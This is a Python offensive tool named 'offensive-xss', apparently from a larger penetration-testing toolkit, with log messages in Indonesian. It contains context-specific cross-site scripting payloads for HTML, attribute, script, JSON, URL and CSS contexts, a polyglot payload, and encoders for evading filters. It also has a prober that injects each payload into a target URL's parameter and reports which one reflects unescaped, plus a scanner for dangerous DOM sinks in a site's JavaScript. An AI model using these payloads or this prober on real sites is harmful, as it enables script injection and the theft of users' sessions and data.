#!/usr/bin/env python3
"""offensive-xss - context-aware payload factory and prober.

Finds where a reflection lands (HTML body, attribute, script, JSON, URL) and emits
the payload that survives that context, plus DOM-sink mining from JavaScript and a
probe mode that reports which payload reflected unescaped.
"""
import argparse
import html
import json
import os
import re
import sys
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

PAYLOADS = {
    "html": ['<img src=x onerror=alert(1)>', '<svg onload=alert(1)>',
             '<script>alert(1)</script>', '<details open ontoggle=alert(1)>'],
    "attr-double": ['" onmouseover="alert(1)', '" autofocus onfocus="alert(1)'],
    "attr-single": ["' onmouseover='alert(1)", "' autofocus onfocus='alert(1)"],
    "script": ["';alert(1);//", "</script><script>alert(1)</script>",
               "\\';alert(1);//"],
    "url": ["javascript:alert(1)", "data:text/html,<script>alert(1)</script>"],
    "json": ['"};alert(1);//', '\\"};alert(1);//'],
    "comment": ["--><script>alert(1)</script>"],
    "css": ["</style><script>alert(1)</script>", "expression(alert(1))"],
}

POLYGLOT = """jaVasCript:/*-/*`/*\\`/*'/*"/**/(/* */oNcliCk=alert(1) )//%0D%0A%0d%0a//</stYle/</titLe/</tel>">\\x3csVg/<sVg/oNloAd=alert(1)//>\\x3e"""

DOM_SINKS = [
    r"innerHTML\s*=", r"outerHTML\s*=", r"document\.write\s*\(", r"insertAdjacentHTML",
    r"eval\s*\(", r"setTimeout\s*\(\s*['\"`]", r"location\s*=", r"location\.href\s*=",
    r"\.src\s*=", r"dangerouslySetInnerHTML", r"v-html", r"\$\([^)]*\)\.html\(",
]

ENCODERS = {
    "none": lambda s: s,
    "url": lambda s: urllib.parse.quote(s, safe=""),
    "html": lambda s: "".join(f"&#{ord(c)};" for c in s),
    "hex": lambda s: "".join(f"\\x{ord(c):02x}" for c in s),
    "unicode": lambda s: "".join(f"\\u{ord(c):04x}" for c in s),
    "base64": lambda s: __import__("base64").b64encode(s.encode()).decode(),
}


def scripts(html_text, base):
    urls = set(re.findall(r'<script[^>]+src=["\']([^"\']+)', html_text, re.I))
    out = []
    for u in urls:
        if u.startswith("//"):
            u = "https:" + u
        elif u.startswith("/"):
            u = "/".join(base.split("/")[:3]) + u
        elif not u.startswith("http"):
            u = base.rstrip("/") + "/" + u
        out.append(u)
    return sorted(set(out))


def dom_scan(files, timeout):
    hits = []
    for u in files[:20]:
        r = net.get(u, timeout=timeout)
        if not r.status:
            continue
        for pat in DOM_SINKS:
            for m in re.finditer(pat, r.text):
                snippet = r.text[max(0, m.start() - 40):m.end() + 80].replace("\n", " ")
                hits.append((u.split("/")[-1], pat.replace("\\", ""), snippet[:120]))
                break
    return hits


def run(a):
    log.banner("xss")
    if not a.url:
        for ctx, pls in PAYLOADS.items():
            log.info(ctx)
            for p in pls:
                log.raw(f"    {p}")
        log.info("polyglot")
        log.raw("    " + POLYGLOT)
        return 0

    if "?" not in a.url and "FUZZ" not in a.url:
        log.err("URL butuh ?param=1 atau FUZZ")
        return 1

    base = net.get(a.url.replace("FUZZ", "1"), timeout=a.timeout)
    scripts_list = scripts(base.text, a.url)
    log.info(f"{len(scripts_list)} script")

    if a.dom:
        for name, pat, snip in dom_scan(scripts_list, a.timeout):
            log.ok(f"{name}: {pat}")
            log.raw(f"    {snip}")

    log.info("probe refleksi")
    hits = []
    for ctx, pls in PAYLOADS.items():
        for p in pls:
            pl = p.replace("alert(1)", f"alert('mred{a.seed}')")
            if "FUZZ" in a.url:
                u = a.url.replace("FUZZ", urllib.parse.quote(pl, safe=""))
            else:
                u = a.url.replace("=", "=" + urllib.parse.quote(pl, safe=""), 1)
            r = net.get(u, timeout=a.timeout)
            token = f"mred{a.seed}"
            if token not in r.text:
                continue
            if html.escape(pl) in r.text and pl not in r.text:
                log.info(f"{ctx}: ter-encode")
                continue
            log.ok(f"{ctx}: REFLEKSI MENTAH -> {pl[:60]}")
            hits.append((ctx, pl, r.status))
            break

    if not hits:
        log.warn("nol refleksi mentah")

    if a.encode:
        print()
        log.info("encoded payload (untuk filter naif)")
        for name, fn in ENCODERS.items():
            log.raw(f"    {name:<8} {fn(PAYLOADS['html'][0])[:90]}")

    if a.out:
        os.makedirs(a.out, exist_ok=True)
        with open(os.path.join(a.out, "xss-payloads.json"), "w") as f:
            json.dump({"payloads": PAYLOADS, "polyglot": POLYGLOT, "hits": hits}, f, indent=2)
        log.ok(f"-> {a.out}/xss-payloads.json")
    if a.evidence and hits:
        log.save(a.evidence, "xss.txt",
                 "\n".join("\t".join(map(str, h)) for h in hits))
    return 0


def add_args(p):
    p.add_argument("--url", default="", help="https://t/?q=FUZZ atau ?q=1")
    p.add_argument("--dom", action="store_true", help="scan DOM sink di bundle JS")
    p.add_argument("--encode", action="store_true")
    p.add_argument("--seed", default="77")
    p.add_argument("--out", default="")
    p.add_argument("--timeout", type=float, default=12)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_xss", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
